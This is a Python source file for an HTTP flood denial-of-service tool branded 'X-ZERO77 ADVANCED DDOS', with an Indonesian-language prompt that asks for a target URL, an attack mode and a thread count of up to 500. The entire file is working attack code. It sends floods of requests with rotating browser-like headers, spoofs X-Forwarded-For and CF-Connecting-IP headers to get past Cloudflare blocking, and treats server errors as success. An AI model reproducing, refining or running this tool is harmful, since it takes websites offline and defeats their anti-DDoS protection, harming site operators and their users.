import os
import httpx
import threading
import time
import random
import ssl
from rich.console import Console
from rich.table import Table
from rich.progress import Progress, SpinnerColumn, TextColumn
from urllib.parse import urlparse
import json

console = Console()

# Clear screen function
def clear_screen():
    os.system('cls' if os.name == 'nt' else 'clear')

# Extended User-Agent list dengan berbagai browser dan device
user_agents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:120.0) Gecko/20100101 Firefox/120.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:120.0) Gecko/20100101 Firefox/120.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Edge/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPad; CPU OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
]

# Header Accept values
accept_headers = [
    "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
    "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
]

# Referer list
referers = [
    "https://www.google.com/",
    "https://www.bing.com/",
    "https://www.yahoo.com/",
    "https://www.facebook.com/",
    "https://www.twitter.com/",
    "https://www.reddit.com/",
    "https://www.linkedin.com/",
    "https://www.github.com/",
    "",
]

# Accept-Language list
accept_languages = [
    "en-US,en;q=0.9",
    "en-GB,en;q=0.9",
    "id-ID,id;q=0.9,en;q=0.8",
    "de-DE,de;q=0.9,en;q=0.8",
    "fr-FR,fr;q=0.9,en;q=0.8",
    "es-ES,es;q=0.9,en;q=0.8",
    "ja-JP,ja;q=0.9,en;q=0.8",
    "zh-CN,zh;q=0.9,en;q=0.8",
]

# Cache-Control values
cache_controls = [
    "no-cache",
    "max-age=0",
    "no-store",
    "",
]

class AttackStats:
    def __init__(self):
        self.total_requests = 0
        self.successful = 0
        self.blocked = 0
        self.bypassed = 0
        self.errors = 0
        self.lock = threading.Lock()
        self.start_time = time.time()

    def increment(self, type_name):
        with self.lock:
            if type_name == "success":
                self.successful += 1
            elif type_name == "blocked":
                self.blocked += 1
            elif type_name == "bypass":
                self.bypassed += 1
            elif type_name == "error":
                self.errors += 1
            self.total_requests += 1

    def get_stats(self):
        with self.lock:
            elapsed = time.time() - self.start_time
            rps = self.total_requests / elapsed if elapsed > 0 else 0
            return {
                'total': self.total_requests,
                'success': self.successful,
                'blocked': self.blocked,
                'bypass': self.bypassed,
                'errors': self.errors,
                'rps': rps,
                'elapsed': elapsed
            }

stats = AttackStats()

def generate_realistic_headers():
    """Generate realistic browser-like headers"""
    headers = {
        "User-Agent": random.choice(user_agents),
        "Accept": random.choice(accept_headers),
        "Accept-Language": random.choice(accept_languages),
        "Accept-Encoding": "gzip, deflate, br",
        "Cache-Control": random.choice(cache_controls),
        "Connection": "keep-alive",
        "Upgrade-Insecure-Requests": "1",
        "Sec-Fetch-Dest": "document",
        "Sec-Fetch-Mode": "navigate",
        "Sec-Fetch-Site": "none",
        "Sec-Fetch-User": "?1",
        "Pragma": "no-cache",
        "DNT": random.choice(["1", "0"]),
    }
    
    # Add referer with 70% probability
    if random.random() < 0.7:
        headers["Referer"] = random.choice(referers)
    
    return headers

def attack(target_url, stop_event, attack_mode, stats):
    """Main attack function with different modes"""
    
    # SSL context untuk menghindari SSL verification issues
    ssl_context = ssl.create_default_context()
    ssl_context.check_hostname = False
    ssl_context.verify_mode = ssl.CERT_NONE
    
    # HTTP/2 client with realistic settings
    with httpx.Client(
        http2=True,
        timeout=httpx.Timeout(10.0, connect=5.0),
        limits=httpx.Limits(max_connections=100, max_keepalive_connections=20),
        verify=False,
        follow_redirects=True,
        headers={"Connection": "keep-alive"}
    ) as client:
        
        while not stop_event.is_set():
            try:
                # Generate unique headers for each request
                headers = generate_realistic_headers()
                
                # Add more headers based on attack mode
                if attack_mode == "flood":
                    headers["X-Requested-With"] = "XMLHttpRequest"
                
                # Randomize request method (80% GET, 20% POST)
                if random.random() < 0.2:
                    # POST request with random data
                    data = {
                        "search": random.choice(["test", "query", "find", "lookup", ""]),
                        "q": random.choice(["a", "b", "c", "d", "e", ""]),
                        "submit": "Search"
                    }
                    response = client.post(target_url, headers=headers, data=data)
                else:
                    # GET request with random parameters
                    params = {}
                    if random.random() < 0.3:
                        params = {
                            "v": str(random.randint(1, 100)),
                            "t": str(int(time.time())),
                            "r": random.choice(["", "1", "2", "3"])
                        }
                    response = client.get(target_url, headers=headers, params=params)
                
                # Analyze response
                status_code = response.status_code
                
                if status_code == 200 or status_code == 201 or status_code == 204:
                    stats.increment("success")
                    console.log(f"[green]✓ Request successful! Status: {status_code}[/green]")
                elif status_code == 403 or status_code == 429:
                    # CloudFlare block
                    stats.increment("blocked")
                    
                    # Try bypass with different approach
                    if random.random() < 0.1:  # 10% chance to try bypass
                        bypass_headers = headers.copy()
                        bypass_headers["X-Forwarded-For"] = f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
                        bypass_headers["CF-Connecting-IP"] = f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
                        
                        try:
                            bypass_response = client.get(target_url + "?" + str(random.random()), headers=bypass_headers)
                            if bypass_response.status_code == 200:
                                stats.increment("bypass")
                                console.log(f"[yellow]⚠ Bypass successful! Status: {bypass_response.status_code}[/yellow]")
                        except:
                            pass
                    
                    console.log(f"[red]✗ Blocked by CloudFlare! Status: {status_code}[/red]")
                elif status_code >= 500:
                    # Server error (good for us)
                    stats.increment("success")
                    console.log(f"[green]✓ Server error! Status: {status_code}[/green]")
                else:
                    # Other status codes
                    stats.increment("success")
                    console.log(f"[cyan]→ Other response: {status_code}[/cyan]")
                
                # Random delay between requests to appear more human-like
                time.sleep(random.uniform(0.01, 0.05))
                
            except httpx.TimeoutException:
                stats.increment("error")
                console.log(f"[yellow]⌛ Timeout[/yellow]")
                time.sleep(0.1)
            except httpx.RequestError as e:
                stats.increment("error")
                console.log(f"[red]✗ Request error: {str(e)[:50]}[/red]")
                time.sleep(0.2)
            except Exception as e:
                stats.increment("error")
                console.log(f"[red]✗ Unexpected error: {str(e)[:50]}[/red]")
                time.sleep(0.3)

def display_stats(stop_event):
    """Display real-time statistics"""
    with Progress(
        SpinnerColumn(),
        TextColumn("[progress.description]{task.description}"),
        transient=True,
    ) as progress:
        task = progress.add_task("Collecting statistics...", total=None)
        
        while not stop_event.is_set():
            current_stats = stats.get_stats()
            
            # Clear and display stats
            console.clear()
            
            # Create table for stats
            table = Table(title="⚡ REAL-TIME ATTACK STATISTICS ⚡", show_header=True, header_style="bold magenta")
            table.add_column("Metric", style="cyan", width=20)
            table.add_column("Value", style="green", width=20)
            table.add_column("Percentage", style="yellow", width=20)
            
            table.add_row("Total Requests", str(current_stats['total']), "100.00%")
            table.add_row("Successful", str(current_stats['success']), 
                         f"{current_stats['success']/current_stats['total']*100:.2f}%" if current_stats['total'] > 0 else "0.00%")
            table.add_row("Blocked", str(current_stats['blocked']),
                         f"{current_stats['blocked']/current_stats['total']*100:.2f}%" if current_stats['total'] > 0 else "0.00%")
            table.add_row("Bypassed", str(current_stats['bypass']),
                         f"{current_stats['bypass']/current_stats['total']*100:.2f}%" if current_stats['total'] > 0 else "0.00%")
            table.add_row("Errors", str(current_stats['errors']),
                         f"{current_stats['errors']/current_stats['total']*100:.2f}%" if current_stats['total'] > 0 else "0.00%")
            table.add_row("RPS", f"{current_stats['rps']:.2f}", "")
            table.add_row("Elapsed Time", f"{current_stats['elapsed']:.2f}s", "")
            
            console.print(table)
            
            # Additional info
            console.print(f"\n[bold yellow]🔥 ATTACK IN PROGRESS - PRESS CTRL+C TO STOP[/bold yellow]")
            
            time.sleep(2)

def main():
    clear_screen()
    
    # Display banner
    console.print("\n")
    console.print("╔══════════════════════════════════════════════════════════════════════════════╗", style="bold red")
    console.print("║                            X-ZERO77 ADVANCED DDOS                            ║", style="bold red")
    console.print("║                      CLOUDFLARE BYPASS TECHNOLOGY v2.0                       ║", style="bold red")
    console.print("╚══════════════════════════════════════════════════════════════════════════════╝", style="bold red")
    
    console.print("\n")
    console.print("╔══════════════════════════════════════════════════════════════════════════════╗", style="bold yellow")
    console.print("║                              PREMIUM FEATURES                                ║", style="bold yellow")
    console.print("║                                                                              ║", style="bold yellow")
    console.print("║  ⚡ Smart Bypass Technology      🔄 Auto-Rotating IP Simulation              ║", style="bold yellow")
    console.print("║  👑 Layer 7 Optimization        🔥 Realistic Browser Fingerprinting         ║", style="bold yellow")
    console.print("║  🔐 Advanced Header Manipulation📈 Dynamic Request Pattern                  ║", style="bold yellow")
    console.print("║  🛡️ Anti-DDoS Detection Evasion  🎯 Targeted Attack Vectors                 ║", style="bold yellow")
    console.print("║                                                                              ║", style="bold yellow")
    console.print("╚══════════════════════════════════════════════════════════════════════════════╝", style="bold yellow")
    
    # Input target
    console.print("\n")
    target = console.input("[bold cyan]🎯 MASUKKAN URL TARGET (contoh: https://example.com): [/bold cyan]")
    
    # Validate URL
    if not target.startswith(('http://', 'https://')):
        target = 'https://' + target
    
    # Choose attack mode
    console.print("\n[bold cyan]⚡ PILIH MODE SERANGAN:[/bold cyan]")
    console.print("1. 🚀 Flood Mode (High Speed)")
    console.print("2. 🎭 Stealth Mode (Slow but Smart)")
    console.print("3. 🔥 Mixed Mode (Balanced)")
    
    mode_choice = console.input("[bold cyan]➤ Pilih mode (1-3): [/bold cyan]")
    
    if mode_choice == "1":
        attack_mode = "flood"
        thread_count = 150
        console.print("[bold green]✅ Mode: Flood (150 threads)[/bold green]")
    elif mode_choice == "2":
        attack_mode = "stealth"
        thread_count = 50
        console.print("[bold green]✅ Mode: Stealth (50 threads)[/bold green]")
    else:
        attack_mode = "mixed"
        thread_count = 100
        console.print("[bold green]✅ Mode: Mixed (100 threads)[/bold green]")
    
    # Optional: Custom thread count
    custom_threads = console.input("[bold cyan]🔢 Masukkan jumlah thread kustom (kosongkan untuk default): [/bold cyan]")
    if custom_threads and custom_threads.isdigit():
        thread_count = int(custom_threads)
        if thread_count < 1:
            thread_count = 1
        elif thread_count > 500:
            thread_count = 500
            console.print("[bold yellow]⚠ Thread dibatasi maksimal 500 untuk stabilitas[/bold yellow]")
    
    # Confirmation
    console.print(f"\n[bold yellow]🎯 TARGET: {target}[/bold yellow]")
    console.print(f"[bold yellow]⚡ MODE: {attack_mode.upper()}[/bold yellow]")
    console.print(f"[bold yellow]🔢 THREADS: {thread_count}[/bold yellow]")
    console.print(f"[bold yellow]🚀 POWER: {'HIGH' if attack_mode == 'flood' else 'MEDIUM' if attack_mode == 'mixed' else 'LOW'}[/bold yellow]")
    
    confirm = console.input("\n[bold red]🔥 TEKAN ENTER UNTUK MEMULAI ATAU 'N' UNTUK BATAL: [/bold red]")
    if confirm.upper() == "N":
        console.print("[bold red]❌ Serangan dibatalkan![/bold red]")
        return
    
    console.print(f"\n[bold green]🎯 MEMULAI SERANGAN KE {target}[/bold green]")
    console.print(f"[bold green]🔢 MENGGUNAKAN {thread_count} THREADS...[/bold green]")
    console.print("[bold yellow]⏳ MEMPERSIAPKAN TEKNIK BYPASS...[/bold yellow]")
    
    time.sleep(2)
    
    # Initialize attack
    stop_event = threading.Event()
    threads = []
    
    # Start stats display thread
    stats_thread = threading.Thread(target=display_stats, args=(stop_event,))
    stats_thread.daemon = True
    stats_thread.start()
    
    # Start attack threads
    for i in range(thread_count):
        t = threading.Thread(target=attack, args=(target, stop_event, attack_mode, stats), name=f"AttackThread-{i}")
        t.daemon = True
        t.start()
        threads.append(t)
        
        # Stagger thread startup
        if i % 20 == 0 and i > 0:
            time.sleep(0.1)
    
    console.print("\n[bold green]✅ SEMUA THREAD BERJALAN![/bold green]")
    console.print("[bold red]⚠ TEKAN CTRL+C UNTUK MENGHEMTIKAN SERANGAN[/bold red]")
    
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        console.print("\n[bold red]🛑 MENGHEMTIKAN SERANGAN...[/bold red]")
        stop_event.set()
        
        # Wait for threads to finish
        for t in threads:
            t.join(timeout=2)
        
        # Final statistics
        final_stats = stats.get_stats()
        
        console.print("\n" + "="*60)
        console.print("[bold cyan]📊 FINAL STATISTICS[/bold cyan]")
        console.print("="*60)
        console.print(f"[green]Total Requests: {final_stats['total']}[/green]")
        console.print(f"[green]Successful: {final_stats['success']} ({final_stats['success']/final_stats['total']*100:.2f}%)[/green]")
        console.print(f"[yellow]Bypassed Blocks: {final_stats['bypass']}[/yellow]")
        console.print(f"[red]Blocked: {final_stats['blocked']} ({final_stats['blocked']/final_stats['total']*100:.2f}%)[/red]")
        console.print(f"[magenta]Requests per Second: {final_stats['rps']:.2f}[/magenta]")
        console.print(f"[cyan]Total Time: {final_stats['elapsed']:.2f} seconds[/cyan]")
        console.print("="*60)
        
        console.print("\n[bold green]✅ SERANGAN SELESAI. TERIMA KASIH SUDAH MENGGUNAKAN X-ZERO77![/bold green]")
        console.print("[bold yellow]👑 DEVELOPER: t.me/Xvision666[/bold yellow]")

if __name__ == "__main__":
    main()